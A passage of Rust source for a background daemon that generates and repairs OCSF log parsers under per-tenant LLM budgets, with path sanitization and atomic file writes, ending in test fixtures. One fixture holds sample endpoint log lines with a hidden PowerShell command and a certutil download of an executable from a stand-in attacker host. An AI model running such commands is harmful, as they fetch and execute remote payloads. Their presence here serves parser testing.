                    st.record_attempt_failure(&qkey, now_ms);
                    report.errors.push(format!(
                        "llm forge error for ({}, {}): {err}",
                        entry.tenant_id, entry.fingerprint
                    ));
                }
            }
        }

        // ---------------------------------------------------------------------
        // Step 4: Scan DriftTelemetry exceeding DriftPolicy & repair within budget
        // ---------------------------------------------------------------------
        let drift_snaps = registry.all_drift_snapshots();
        report.drift_scanned = drift_snaps.len();

        for snap in drift_snaps {
            let trigger = self.bridge.evaluate_drift(&snap);
            if !trigger.is_triggered() {
                continue;
            }
            let tenant_id = snap
                .tenant_scope
                .as_deref()
                .map(normalize_tenant_id)
                .unwrap_or_else(|| DEFAULT_TENANT_ID.to_string());
            if self
                .bridge
                .blocked_repair_cooldown_remaining_secs(&tenant_id, &snap.parser_name)
                .is_some()
            {
                continue;
            }
            // B6: Per-parser promotion cooldown / flap breaker so ForgeDaemon cannot flap
            // on noisy feeds every 60s.
            let min_promote_secs = self
                .config
                .min_promote_interval_secs
                .max(self.bridge.drift_policy().min_promote_interval_secs);
            if min_promote_secs > 0 {
                let in_bridge_cooldown = self
                    .bridge
                    .promotion_cooldown_remaining_secs(&tenant_id, &snap.parser_name)
                    .is_some();
                let in_daemon_cooldown = {
                    let st = self.state.lock().expect("forge daemon state lock poisoned");
                    st.last_promoted_at_ms
                        .get(&(tenant_id.clone(), snap.parser_name.to_ascii_lowercase()))
                        .is_some_and(|&last_ms| {
                            now_ms.saturating_sub(last_ms)
                                < (min_promote_secs as i64).saturating_mul(1_000)
                        })
                };
                if in_bridge_cooldown || in_daemon_cooldown {
                    continue;
                }
            }
            let current_rev = self
                .bridge
                .get_tracked_record_for_tenant(&tenant_id, &snap.parser_name)
                .map(|r| r.revision)
                .unwrap_or(0);
            if !self.config.auto_promote {
                let already_staged = {
                    let st = self.state.lock().expect("forge daemon state lock poisoned");
                    st.staged_drift_keys.contains(&(
                        tenant_id.clone(),
                        snap.parser_name.to_ascii_lowercase(),
                        current_rev,
                    ))
                };
                if already_staged {
                    continue;
                }
            }

            let resolved = match self.bridge.resolve_existing_parser_source(
                Some(&tenant_id),
                &snap.parser_name,
                auto_parsers_dir,
            ) {
                Ok(r) => r,
                Err(_) => continue,
            };

            let drift_samples = ForgeAutoSynthesizer::drift_samples_for_trigger(&snap, &trigger);

            // Try $0 offline drift repair first!
            let offline_repair = self
                .bridge
                .repair_and_maybe_promote_with_engine(
                    Some(&self.offline_engine),
                    registry,
                    &resolved.parser_yaml,
                    &drift_samples,
                    &resolved.tenant_id,
                    &resolved.fingerprints,
                    Some(&snap.parser_name),
                    auto_parsers_dir,
                    self.config.auto_promote,
                )
                .await;
            match offline_repair {
                Ok(outcome) if outcome.promotion_allowed => {
                    self.finalize_drift_repair(
                        auto_parsers_dir,
                        &resolved.tenant_id,
                        &snap.parser_name,
                        current_rev,
                        &outcome,
                        now_ms,
                        &mut report,
                    );
                    continue;
                }
                Ok(_) => {}
                Err(err) => {
                    self.bridge.record_drift_blocked_with_dir(
                        &resolved.tenant_id,
                        &snap.parser_name,
                        format!("offline drift repair error: {err}"),
                        Vec::new(),
                        auto_parsers_dir,
                    );
                }
            }

            if !llm_available {
                continue;
            }

            let reserved_snapshot = {
                let mut st = self.state.lock().expect("forge daemon state lock poisoned");
                st.reserve_llm_call(&resolved.tenant_id, now_ms, &self.config)
            };
            let Ok(reserved_snap) = reserved_snapshot else {
                throttled_set.insert(resolved.tenant_id.clone());
                continue;
            };
            persist_daemon_budgets_atomic(auto_parsers_dir, &reserved_snap);

            match self
                .bridge
                .repair_and_maybe_promote_with_engine(
                    None,
                    registry,
                    &resolved.parser_yaml,
                    &drift_samples,
                    &resolved.tenant_id,
                    &resolved.fingerprints,
                    Some(&snap.parser_name),
                    auto_parsers_dir,
                    self.config.auto_promote,
                )
                .await
            {
                Ok(outcome) => {
                    let repair_usage = outcome.token_usage.clone().unwrap_or_default();
                    let updated_snap = {
                        let mut st = self.state.lock().expect("forge daemon state lock poisoned");
                        st.reconcile_reserved_llm_spend(
                            &resolved.tenant_id,
                            now_ms,
                            &repair_usage,
                            &self.config,
                        )
                    };
                    persist_daemon_budgets_atomic(auto_parsers_dir, &updated_snap);
                    if outcome.promotion_allowed {
                        self.finalize_drift_repair(
                            auto_parsers_dir,
                            &resolved.tenant_id,
                            &snap.parser_name,
                            current_rev,
                            &outcome,
                            now_ms,
                            &mut report,
                        );
                    }
                }
                Err(err) => {
                    // 1 LLM call + floor USD already pre-reserved & persisted before `.await`.
                    self.bridge.record_drift_blocked_with_dir(
                        &resolved.tenant_id,
                        &snap.parser_name,
                        format!("llm drift repair error: {err}"),
                        Vec::new(),
                        auto_parsers_dir,
                    );
                    report.errors.push(format!(
                        "llm drift repair error for ({}, {}): {err}",
                        resolved.tenant_id, snap.parser_name
                    ));
                }
            }
        }

        report.budget_throttled_tenants = throttled_set.into_iter().collect();
        {
            let mut st = self.state.lock().expect("forge daemon state lock poisoned");
            st.cycles_run = st.cycles_run.saturating_add(1);
            st.last_cycle_ms = Some(now_ms);
        }
        report
    }

    #[allow(clippy::too_many_arguments)]
    fn finalize_forged_bucket(
        &self,
        registry: &ParserRegistry,
        auto_parsers_dir: Option<&Path>,
        qkey: &QuarantineKey,
        source_hint: Option<&str>,
        samples: &[String],
        artifact: ForgeArtifact,
        used_llm: bool,
        now_ms: i64,
        report: &mut ForgeDaemonCycleReport,
    ) {
        let tenant_id = qkey.tenant_id.as_str();
        let fingerprint = qkey.fingerprint.as_str();
        if self.config.auto_promote {
            match self.bridge.promote_verified_artifact(
                registry,
                artifact,
                tenant_id,
                fingerprint,
                samples,
                auto_parsers_dir,
            ) {
                Ok(res) if res.promoted => {
                    let mut st = self.state.lock().expect("forge daemon state lock poisoned");
                    st.clear_attempt(qkey);
                    st.record_promoted(tenant_id, &res.parser_name, now_ms);
                    if used_llm {
                        st.auto_forged_llm = st.auto_forged_llm.saturating_add(1);
                        report.auto_forged_llm += 1;
                    } else {
                        st.auto_forged_offline = st.auto_forged_offline.saturating_add(1);
                        report.auto_forged_offline += 1;
                    }
                    report.promoted_count += 1;
                }
                Ok(res) => {
                    let mut st = self.state.lock().expect("forge daemon state lock poisoned");
                    st.record_attempt_failure(qkey, now_ms);
                    if let Some(reason) = res.rejection_reason {
                        report.errors.push(format!(
                            "auto-promote refused for ({tenant_id}, {fingerprint}): {reason}"
                        ));
                    }
                }
                Err(err) => {
                    let mut st = self.state.lock().expect("forge daemon state lock poisoned");
                    st.record_attempt_failure(qkey, now_ms);
                    report.errors.push(format!(
                        "auto-promote error for ({tenant_id}, {fingerprint}): {err}"
                    ));
                }
            }
        } else {
            let staged_dir_name = if qkey.source_type_id != 0
                || (!qkey.normalized_source_hint.is_empty()
                    && !artifact
                        .parser_name
                        .to_ascii_lowercase()
                        .starts_with(&qkey.normalized_source_hint))
            {
                let disc = xxh3_64(
                    format!(
                        "{}|{}|{}",
                        qkey.source_type_id, qkey.normalized_source_hint, qkey.fingerprint
                    )
                    .as_bytes(),
                ) as u32;
                format!("{}_{disc:08x}", artifact.parser_name)
            } else {
                artifact.parser_name.clone()
            };
            let staged_path = auto_parsers_dir.and_then(|dir| {
                persist_staged_draft_atomic(
                    dir,
                    tenant_id,
                    &staged_dir_name,
                    &artifact.parser_yaml,
                )
                .ok()
                .map(|p| p.display().to_string())
            });
            let draft_key = StagedDraftKey {
                tenant_id: tenant_id.to_string(),
                source_type_id: qkey.source_type_id,
                normalized_source_hint: qkey.normalized_source_hint.clone(),
                fingerprint: fingerprint.to_string(),
                parser_name_lc: artifact.parser_name.to_ascii_lowercase(),
            };
            let draft = StagedParserDraft {
                parser_name: artifact.parser_name.clone(),
                tenant_id: tenant_id.to_string(),
                fingerprint: fingerprint.to_string(),
                source_type_id: qkey.source_type_id,
                source_hint: source_hint.map(str::to_owned),
                source_type: artifact.source_type,
                ocsf_version: artifact.ocsf_version,
                backend_used: artifact.backend_used,
                is_drift_repair: false,
                staged_at_ms: now_ms,
                parser_yaml: artifact.parser_yaml,
                staged_path,
            };
            let mut st = self.state.lock().expect("forge daemon state lock poisoned");
            let evicted = st.insert_staged_draft(draft_key, draft, StagedDraftLimits::current());
            st.record_attempt_staged(qkey, now_ms);
            if used_llm {
                st.auto_forged_llm = st.auto_forged_llm.saturating_add(1);
                report.auto_forged_llm += 1;
            } else {
                st.auto_forged_offline = st.auto_forged_offline.saturating_add(1);
                report.auto_forged_offline += 1;
            }
            drop(st);
            report.staged_count += 1;
            drop_evicted_drafts(auto_parsers_dir, tenant_id, &evicted, report);
        }
    }

    #[allow(clippy::too_many_arguments)]
    fn finalize_drift_repair(
        &self,
        auto_parsers_dir: Option<&Path>,
        tenant_id: &str,
        parser_name: &str,
        prior_revision: u64,
        outcome: &DriftCheckOutcome,
        now_ms: i64,
        report: &mut ForgeDaemonCycleReport,
    ) {
        if self.config.auto_promote {
            if outcome.promoted_v2 {
                let mut st = self.state.lock().expect("forge daemon state lock poisoned");
                st.record_promoted(tenant_id, parser_name, now_ms);
                st.drift_repaired = st.drift_repaired.saturating_add(1);
                report.drift_repaired += 1;
                report.promoted_count += 1;
            }
        } else if let Some(ref repaired_yaml) = outcome.repaired_yaml {
            let staged_path = auto_parsers_dir.and_then(|dir| {
                persist_staged_draft_atomic(dir, tenant_id, parser_name, repaired_yaml)
                    .ok()
                    .map(|p| p.display().to_string())
            });
            let draft = StagedParserDraft {
                parser_name: parser_name.to_string(),
                tenant_id: tenant_id.to_string(),
                fingerprint: String::new(),
                source_type_id: 0,
                source_hint: None,
                source_type: parser_name
                    .strip_suffix("_ocsf")
                    .unwrap_or(parser_name)
                    .to_string(),
                ocsf_version: self.bridge.ocsf_version().to_string(),
                backend_used: outcome
                    .backend_used
                    .clone()
                    .unwrap_or_else(|| "drift-repair".to_string()),
                is_drift_repair: true,
                staged_at_ms: now_ms,
                parser_yaml: repaired_yaml.clone(),
                staged_path,
            };
            let mut st = self.state.lock().expect("forge daemon state lock poisoned");
            let evicted = st.insert_staged_draft(
                StagedDraftKey {
                    tenant_id: tenant_id.to_string(),
                    source_type_id: 0,
                    normalized_source_hint: String::new(),
                    fingerprint: String::new(),
                    parser_name_lc: parser_name.to_ascii_lowercase(),
                },
                draft,
                StagedDraftLimits::current(),
            );
            st.record_staged_drift(tenant_id, parser_name.to_ascii_lowercase(), prior_revision);
            st.drift_repaired = st.drift_repaired.saturating_add(1);
            drop(st);
            report.drift_repaired += 1;
            report.staged_count += 1;
            drop_evicted_drafts(auto_parsers_dir, tenant_id, &evicted, report);
        }
    }

    /// Spawn the background [`ForgeDaemon`] Tokio loop. Callers should gate startup on
    /// `config.enabled` (`NANO_FORGE_DAEMON_ENABLED=true`).
    pub fn spawn(
        self: &Arc<Self>,
        registry: Arc<ParserRegistry>,
        auto_parsers_dir: Option<PathBuf>,
    ) -> ForgeDaemonHandle {
        if let Some(ref dir) = auto_parsers_dir {
            self.load_persisted_budgets(dir);
        }
        let daemon = Arc::clone(self);
        let interval_secs = self.config.interval_secs.max(1);
        let (stop_tx, mut stop_rx) = tokio::sync::watch::channel(false);
        let join_handle = tokio::spawn(async move {
            let mut ticker = tokio::time::interval(Duration::from_secs(interval_secs));
            ticker.set_missed_tick_behavior(tokio::time::MissedTickBehavior::Skip);
            // Skip immediate t=0 tick so boot finishes before the first autonomous scan.
            ticker.tick().await;
            loop {
                tokio::select! {
                    changed = stop_rx.changed() => {
                        if changed.is_err() || *stop_rx.borrow() {
                            break;
                        }
                    }
                    _ = ticker.tick() => {
                        let rep = daemon.run_once(&registry, auto_parsers_dir.as_deref()).await;
                        tracing::debug!(
                            buckets_scanned = rep.buckets_scanned,
                            buckets_eligible = rep.buckets_eligible,
                            auto_forged_offline = rep.auto_forged_offline,
                            auto_forged_llm = rep.auto_forged_llm,
                            staged_count = rep.staged_count,
                            drift_repaired = rep.drift_repaired,
                            throttled = ?rep.budget_throttled_tenants,
                            "ForgeDaemon background cycle complete"
                        );
                    }
                }
            }
        });
        ForgeDaemonHandle {
            stop_tx,
            join_handle,
        }
    }
}

fn is_llm_backend_name(name: &str) -> bool {
    let lc = name.trim().to_ascii_lowercase();
    !lc.is_empty() && lc != "deterministic-offline" && lc != "offline"
}

fn persist_drift_blocked_atomic(
    auto_parsers_dir: &Path,
    blocked: &BTreeMap<(String, String), DriftBlockedState>,
) {
    if let Err(err) = fs::create_dir_all(auto_parsers_dir) {
        tracing::warn!(
            dir = %auto_parsers_dir.display(),
            error = %err,
            "failed creating auto_parsers_dir for drift-blocked persistence"
        );
        return;
    }
    let rows: Vec<(&(String, String), &DriftBlockedState)> = blocked.iter().collect();
    let bytes = match serde_json::to_vec(&rows) {
        Ok(b) => b,
        Err(err) => {
            tracing::warn!(error = %err, "failed serializing drift-blocked state");
            return;
        }
    };
    let path = auto_parsers_dir.join(DRIFT_BLOCKED_FILENAME);
    if let Err(err) = atomic_write_bytes(&path, &bytes) {
        tracing::warn!(
            path = %path.display(),
            error = %err,
            "failed persisting drift-blocked state atomically"
        );
    }
}

fn persist_daemon_budgets_atomic(
    auto_parsers_dir: Option<&Path>,
    persisted: &PersistedDaemonBudgets,
) {
    let Some(dir) = auto_parsers_dir else {
        return;
    };
    if let Err(err) = fs::create_dir_all(dir) {
        tracing::warn!(
            dir = %dir.display(),
            error = %err,
            "ForgeDaemon failed creating auto_parsers_dir for budget persistence"
        );
        return;
    }
    let bytes = match serde_json::to_vec(persisted) {
        Ok(b) => b,
        Err(err) => {
            tracing::warn!(error = %err, "ForgeDaemon failed serializing daily budgets");
            return;
        }
    };
    let path = dir.join(DAEMON_BUDGET_FILENAME);
    if let Err(err) = atomic_write_bytes(&path, &bytes) {
        tracing::warn!(
            path = %path.display(),
            error = %err,
            "ForgeDaemon failed persisting daily budgets"
        );
    }
}

/// Remove the files of dropped drafts and of the oldest leftovers from earlier runs, and report it.
fn drop_evicted_drafts(
    auto_parsers_dir: Option<&Path>,
    tenant_id: &str,
    evicted: &[StagedParserDraft],
    report: &mut ForgeDaemonCycleReport,
) {
    let remove = |dir: &Path| {
        if let Err(err) = fs::remove_dir_all(dir) {
            tracing::warn!(dir = %dir.display(), error = %err, "could not remove an old staged parser draft");
        }
    };
    for draft in evicted {
        let message = format!(
            "staged draft limit reached: dropped the oldest draft {} of tenant {}; review staged drafts to keep new ones",
            draft.parser_name, draft.tenant_id
        );
        tracing::warn!("{message}");
        report.errors.push(message);
        if let Some(dir) = draft.staged_path.as_deref().and_then(|p| Path::new(p).parent()) {
            remove(dir);
        }
    }
    let Some(root) = auto_parsers_dir else { return };
    let Ok(tenant_dir) = sanitize_tenant_dir(&normalize_tenant_id(tenant_id)) else { return };
    for dir in oldest_staged_dirs(&root.join(STAGED_SUBDIR).join(tenant_dir), MAX_STAGED_DRAFTS_PER_TENANT) {
        remove(&dir);
    }
}

/// Draft directories below `tenant_dir` beyond the newest `keep`, by last write.
fn oldest_staged_dirs(tenant_dir: &Path, keep: usize) -> Vec<PathBuf> {
    let Ok(entries) = fs::read_dir(tenant_dir) else {
        return Vec::new();
    };
    let mut dirs: Vec<(std::time::SystemTime, PathBuf)> = entries
        .flatten()
        .filter(|e| e.file_type().is_ok_and(|t| t.is_dir()))
        .filter_map(|e| Some((e.metadata().ok()?.modified().ok()?, e.path())))
        .collect();
    dirs.sort_by(|a, b| b.0.cmp(&a.0));
    dirs.into_iter().skip(keep).map(|(_, p)| p).collect()
}

fn persist_staged_draft_atomic(
    auto_parsers_dir: &Path,
    tenant_id: &str,
    parser_name: &str,
    parser_yaml: &str,
) -> Result<PathBuf> {
    let safe_tenant = sanitize_tenant_dir(&normalize_tenant_id(tenant_id))?;
    let safe_name = sanitize_parser_name(parser_name)?;
    let draft_dir = auto_parsers_dir
        .join(STAGED_SUBDIR)
        .join(&safe_tenant)
        .join(&safe_name);
    fs::create_dir_all(&draft_dir).with_context(|| {
        format!(
            "failed to create staged draft directory {}",
            draft_dir.display()
        )
    })?;
    let yaml_path = draft_dir.join(PARSER_YAML_FILENAME);
    let sanitized_yaml: std::borrow::Cow<'_, str> =
        match ocsf_forge::vrl_compiler::sanitize_parser_yaml_goldens(parser_yaml, None) {
            Ok((clean, true)) => std::borrow::Cow::Owned(clean),
            _ => std::borrow::Cow::Borrowed(parser_yaml),
        };
    atomic_write_bytes(&yaml_path, sanitized_yaml.as_bytes())?;
    Ok(yaml_path)
}

fn atomic_write_bytes(dest: &Path, data: &[u8]) -> Result<()> {
    let parent = dest
        .parent()
        .ok_or_else(|| anyhow!("destination {} has no parent directory", dest.display()))?;
    let file_name = dest
        .file_name()
        .and_then(|s| s.to_str())
        .ok_or_else(|| anyhow!("invalid destination file name {}", dest.display()))?;
    let nonce = uuid::Uuid::new_v4();
    let tmp_path = parent.join(format!(".{file_name}.{}.{nonce}.tmp", std::process::id()));

    let write_res = (|| -> Result<()> {
        let mut f = fs::File::create(&tmp_path)
            .with_context(|| format!("failed to create temp file {}", tmp_path.display()))?;
        f.write_all(data)
            .with_context(|| format!("failed to write temp file {}", tmp_path.display()))?;
        f.sync_all()
            .with_context(|| format!("failed to fsync temp file {}", tmp_path.display()))?;
        drop(f);
        fs::rename(&tmp_path, dest).with_context(|| {
            format!(
                "failed to atomically rename {} -> {}",
                tmp_path.display(),
                dest.display()
            )
        })?;
        Ok(())
    })();

    if write_res.is_err() {
        let _ = fs::remove_file(&tmp_path);
    }
    write_res
}

/// The sanitized parser name a `parser.yaml` promotes under (the key the forge bridge and the
/// control ledger use), or `None` when the YAML does not parse (the promote fails anyway).
pub fn sanitized_parser_name_from_yaml(parser_yaml: &str) -> Option<String> {
    let parsed = parse_parser_yaml(parser_yaml).ok()?;
    sanitize_parser_name(&parsed.name).ok()
}

/// The sanitized form of a parser name from a request path.
pub fn sanitized_parser_name(raw: &str) -> Option<String> {
    sanitize_parser_name(raw).ok()
}

fn sanitize_parser_name(raw: &str) -> Result<String> {
    let trimmed = raw.trim();
    if trimmed.is_empty() {
        bail!("parser name cannot be empty");
    }
    if trimmed.contains('/') || trimmed.contains('\\') || trimmed.contains("..") {
        bail!("unsafe parser name `{trimmed}`: path traversal characters are forbidden");
    }
    let clean: String = trimmed
        .chars()
        .map(|c| {
            if c.is_ascii_alphanumeric() || c == '_' || c == '-' {
                c.to_ascii_lowercase()
            } else {
                '_'
            }
        })
        .collect();
    let clean = clean.trim_matches(|c| c == '_' || c == '-').to_string();
    if clean.is_empty() || clean == "." || clean == ".." {
        bail!("parser name `{raw}` sanitized to an empty or unsafe identifier");
    }
    if clean.len() > 128 {
        Ok(clean[..128].to_string())
    } else {
        Ok(clean)
    }
}

/// Sanitize a `tenant_id` into a safe, collision-resistant single directory name under
/// `<auto_parsers_dir>/` (rejects path traversal; appends an 8-hex xxh3 suffix whenever
/// sanitization normalizes non-identifier characters so distinct tenants never collide).
pub fn sanitize_tenant_dir(raw: &str) -> Result<String> {
    let trimmed = raw.trim();
    if trimmed.is_empty() {
        return Ok(DEFAULT_TENANT_ID.to_string());
    }
    if trimmed.contains('/') || trimmed.contains('\\') || trimmed.contains("..") {
        bail!("unsafe tenant_id `{trimmed}`: path traversal characters are forbidden");
    }
    let clean: String = trimmed
        .chars()
        .map(|c| {
            if c.is_ascii_alphanumeric() || c == '_' || c == '-' {
                c.to_ascii_lowercase()
            } else {
                '_'
            }
        })
        .collect();
    let trimmed_clean = clean.trim_matches(|c| c == '_' || c == '-').to_string();
    if trimmed_clean.is_empty() || trimmed_clean == "." || trimmed_clean == ".." {
        bail!("tenant_id `{raw}` sanitized to an empty or unsafe directory name");
    }
    let mutated = trimmed_clean != trimmed;
    let truncated = if trimmed_clean.len() > 80 {
        &trimmed_clean[..80]
    } else {
        trimmed_clean.as_str()
    };
    if mutated || trimmed_clean.len() > 80 {
        let h = xxh3_64(trimmed.as_bytes()) as u32;
        Ok(format!("{truncated}_{h:08x}"))
    } else {
        Ok(truncated.to_string())
    }
}

pub(crate) fn normalize_tenant_id(tenant_id: &str) -> String {
    let trimmed = tenant_id.trim();
    if trimmed.is_empty() {
        DEFAULT_TENANT_ID.to_string()
    } else {
        trimmed.to_ascii_lowercase()
    }
}

/// Collect the canonical `<root>/<safe_tenant>` directory (first, if present) followed by any
/// pre-upgrade legacy mixed-case hashed directories (`<root>/<safe_prefix>_<8hex>`, e.g.
/// `acme_<hash>` for pre-upgrade `"Acme"`) whose JSON metadata confirms ownership by
/// `effective_tenant` (or, when no metadata is present and `raw_tenant_id` was supplied with
/// mixed casing, matches `sanitize_tenant_dir(raw_tenant_id)`).
fn collect_matching_tenant_subdirs_best_effort(
    root: &Path,
    effective_tenant: &str,
    safe_tenant: &str,
    raw_tenant_id: Option<&str>,
) -> Vec<(String, PathBuf)> {
    let mut matched: Vec<(String, PathBuf)> = Vec::new();
    let mut seen: HashSet<String> = HashSet::new();
    let canonical_dir = root.join(safe_tenant);
    if canonical_dir.is_dir() {
        seen.insert(safe_tenant.to_string());
        matched.push((safe_tenant.to_string(), canonical_dir));
    }
    if !root.is_dir() {
        return matched;
    }
    let safe_prefix: String = {
        let clean: String = effective_tenant
            .chars()
            .map(|c| {
                if c.is_ascii_alphanumeric() || c == '_' || c == '-' {
                    c.to_ascii_lowercase()
                } else {
                    '_'
                }
            })
            .collect();
        let trimmed_clean = clean.trim_matches(|c| c == '_' || c == '-');
        if trimmed_clean.len() > 80 {
            trimmed_clean[..80].to_string()
        } else {
            trimmed_clean.to_string()
        }
    };
    if safe_prefix.is_empty() {
        return matched;
    }
    let raw_safe = raw_tenant_id.and_then(|raw| sanitize_tenant_dir(raw).ok());
    let legacy_prefix = format!("{safe_prefix}_");
    let mut legacy_dirs: Vec<(String, PathBuf)> = Vec::new();
    if let Ok(read_dir) = fs::read_dir(root) {
        for ent in read_dir.flatten() {
            let path = ent.path();
            if !path.is_dir() {
                continue;
            }
            let top_name = path
                .file_name()
                .and_then(|s| s.to_str())
                .unwrap_or_default();
            if seen.contains(top_name)
                || top_name.starts_with('.')
                || top_name == crate::ingest::pipeline_control::PIPELINES_SUBDIR
            {
                continue;
            }
            let Some(hex_suffix) = top_name.strip_prefix(&legacy_prefix) else {
                continue;
            };
            if hex_suffix.len() != 8 || !hex_suffix.bytes().all(|b| b.is_ascii_hexdigit()) {
                continue;
            }
            let mut saw_any_tenant_meta = false;
            let mut saw_matching_tenant = false;
            let mut inspect_json_tenant = |jpath: &Path| {
                let Ok(raw) = fs::read_to_string(jpath) else {
                    return;
                };
                let Ok(val) = serde_json::from_str::<serde_json::Value>(&raw) else {
                    return;
                };
                if let Some(tid) = val.get("tenant_id").and_then(|v| v.as_str()) {
                    saw_any_tenant_meta = true;
                    if normalize_tenant_id(tid) == effective_tenant {
                        saw_matching_tenant = true;
                    }
                }
            };
            if let Ok(sub_rd) = fs::read_dir(&path) {
                for sub in sub_rd.flatten() {
                    let spath = sub.path();
                    if spath.is_file()
                        && spath
                            .extension()
                            .and_then(|e| e.to_str())
                            .is_some_and(|e| e.eq_ignore_ascii_case("json"))
                    {
                        inspect_json_tenant(&spath);
                    } else if spath.is_dir() {
                        if let Ok(leaf_rd) = fs::read_dir(&spath) {
                            for leaf in leaf_rd.flatten() {
                                let lpath = leaf.path();
                                if lpath.is_file()
                                    && lpath
                                        .extension()
                                        .and_then(|e| e.to_str())
                                        .is_some_and(|e| e.eq_ignore_ascii_case("json"))
                                {
                                    inspect_json_tenant(&lpath);
                                }
                            }
                        }
                    }
                }
            }
            if saw_matching_tenant
                || (!saw_any_tenant_meta && raw_safe.as_deref() == Some(top_name))
            {
                seen.insert(top_name.to_string());
                legacy_dirs.push((top_name.to_string(), path));
            }
        }
    }
    legacy_dirs.sort_by(|a, b| a.0.cmp(&b.0));
    matched.extend(legacy_dirs);
    matched
}

fn collect_baseline_unmapped_keys(
    compiled: &ocsf_forge::verifier::CompiledVrl,
    samples: &[String],
) -> HashSet<String> {
    let mut keys = HashSet::new();
    for sample in samples {
        if let Ok(out) = execute_vrl_on_sample(compiled, sample) {
            if let Some(map) = out.get("unmapped").and_then(JsonValue::as_object) {
                for k in map.keys() {
                    if !k.starts_with('_') {
                        keys.insert(k.clone());
                    }
                }
            }
        }
    }
    keys
}

fn format_verification_rejection(v: &VerificationReport) -> String {
    let mut failed_gates = Vec::new();
    if !v.gate1_compile_ok {
        failed_gates.push("gate1_compile");
    }
    if !v.gate2_runtime_ok {
        failed_gates.push("gate2_runtime");
    }
    if !v.gate3_contract_ok {
        failed_gates.push("gate3_contract");
    }
    if !v.gate4_linter_ok {
        failed_gates.push("gate4_linter");
    }
    if !v.gate5_coverage_ok {
        failed_gates.push("gate5_coverage");
    }
    let codes: Vec<String> = v
        .errors
        .iter()
        .take(5)
        .map(|e| format!("{}:{}", e.gate, e.code))
        .collect();
    format!(
        "5-Gate verification failed (gates=[{}], errors=[{}])",
        failed_gates.join(","),
        codes.join(", ")
    )
}

fn format_drift_block_reason(repair: &DriftRepairResult) -> String {
    let mut reasons = Vec::new();
    if repair.golden_passed < repair.golden_total || !repair.regression_errors.is_empty() {
        reasons.push(format!(
            "golden regression gate failed ({}/{} passed, {} regression errors)",
            repair.golden_passed,
            repair.golden_total,
            repair.regression_errors.len()
        ));
    }
    if !repair.artifact.verification.passed {
        reasons.push(format_verification_rejection(&repair.artifact.verification));
    }
    if reasons.is_empty() {
        "drift repair promotion blocked by safety gate".to_string()
    } else {
        reasons.join("; ")
    }
}

fn placeholder_ir_for_validation(
    name: &str,
    profile: &FeedProfile,
    contract: &OcsfContract,
) -> OcsfParserIr {
    OcsfParserIr {
        parser_name: name.to_string(),
        source_type: name.trim_end_matches("_ocsf").to_string(),
        vendor_name: "Unknown".to_string(),
        product_name: name.to_string(),
        ocsf_version: contract.version().to_string(),
        framing: FramingSpec {
            envelope: profile.envelope,
            format: profile.format.clone(),
            regex_templates: Vec::new(),
        },
        router: RouterSpec {
            discriminator_path: profile.discriminator_path.clone(),
            discriminator_normalize: profile.discriminator_normalize.clone(),
            branches: vec![BranchSpec {
                name: "default".to_string(),
                match_values: Vec::new(),
                match_conditions: Vec::new(),
                class_uid: 0,
                class_name: "Base Event".to_string(),
                category_uid: 0,
                category_name: "Uncategorized".to_string(),
                activity: ActivityRule::Constant {
                    activity_id: 0,
                    activity_name: "Unknown".to_string(),
                },
                time: None,
                status: None,
                severity_source: None,
                bindings: Vec::new(),
                explicit_profiles: Vec::new(),
            }],
        },
        golden_samples: Vec::new(),
    }
}

#[cfg(test)]
pub(crate) mod tests {
    use super::*;
    use crate::ingest::server::{serve_with_config, IngestServerConfig};
    use crate::types::OcsfVersion;
    use ocsf_forge::backend::SynthesisRequest;
    use ocsf_forge::ir::{ActivityRule, BranchSpec, FieldBinding, FramingSpec, RouterSpec, TransformOp};
    use ocsf_forge::types::{DetectedFormat, EnvelopeKind};
    use std::future::Future;
    use std::pin::Pin;

    pub(crate) fn unknown_http_samples() -> Vec<String> {
        vec![
            r#"{"acme_edge_ver":"9.2","timestamp":"2026-11-20T14:00:01Z","client_ip":"10.44.1.10","method":"GET","host":"api.acme-corp.example","path":"/v1/orders","full_url":"https://api.acme-corp.example/v1/orders","status_code":200,"user_agent":"AcmeSDK/2.1","bytes_out":1024}"#.to_string(),
            r#"{"acme_edge_ver":"9.2","timestamp":"2026-11-20T14:00:02Z","client_ip":"10.44.1.11","method":"POST","host":"auth.acme-corp.example","path":"/v1/token","full_url":"https://auth.acme-corp.example/v1/token","status_code":403,"user_agent":"curl/8.6.0","bytes_out":256}"#.to_string(),
            r#"{"acme_edge_ver":"9.2","timestamp":"2026-11-20T14:00:03Z","client_ip":"10.44.1.12","method":"DELETE","host":"vault.acme-corp.example","path":"/v1/secret/4","full_url":"https://vault.acme-corp.example/v1/secret/4","status_code":204,"user_agent":"Go-http-client/2.0","bytes_out":64}"#.to_string(),
        ]
    }

    fn unknown_process_samples() -> Vec<String> {
        vec![
            r#"{"custom_edr_v4":"1","timestamp":"2026-11-20T15:00:01Z","hostname":"wks-edr-01","image":"C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe","pid":4410,"command_line":"powershell.exe -nop -w hidden -c whoami","parent_image":"C:\\Windows\\explorer.exe","parent_pid":1204,"user":"alice","sha256":"e3b0c44298fc1c149afbf4c8996fb92427ae41e4649b934ca495991b7852b855"}"#.to_string(),
            r#"{"custom_edr_v4":"1","timestamp":"2026-11-20T15:00:02Z","hostname":"wks-edr-02","image":"C:\\Windows\\System32\\cmd.exe","pid":5120,"command_line":"cmd.exe /c ipconfig /all","parent_image":"C:\\Windows\\System32\\services.exe","parent_pid":720,"user":"bob","sha256":"2c26b46b68ffc68ff99b453c1d30413413422d706483bfa0f98a5e886266e7ae"}"#.to_string(),
            r#"{"custom_edr_v4":"1","timestamp":"2026-11-20T15:00:03Z","hostname":"wks-edr-03","image":"C:\\Windows\\System32\\certutil.exe","pid":6890,"command_line":"certutil.exe -urlcache -f http://evil.example/a.exe","parent_image":"C:\\Windows\\System32\\cmd.exe","parent_pid":5120,"user":"charlie","sha256":"fcde2b2edba56bf408601fb721fe9b5c338d10ee429ea04fae5511b68fbf8fb9"}"#.to_string(),
        ]
    }

    /// Mock backend that ALWAYS emits an invalid IR (fails static validation / 5-Gate check).
    struct AlwaysFailingBackend;

    impl SynthesizerBackend for AlwaysFailingBackend {
        fn name(&self) -> &str {
            "mock-always-failing"
        }

        fn synthesize<'life0, 'life1, 'life2, 'async_trait>(
            &'life0 self,
            _req: &'life1 SynthesisRequest<'life2>,
        ) -> Pin<Box<dyn Future<Output = Result<OcsfParserIr>> + Send + 'async_trait>>
        where
            'life0: 'async_trait,
            'life1: 'async_trait,
            'life2: 'async_trait,
            Self: 'async_trait,
        {
            Box::pin(async move {
                Ok(OcsfParserIr {
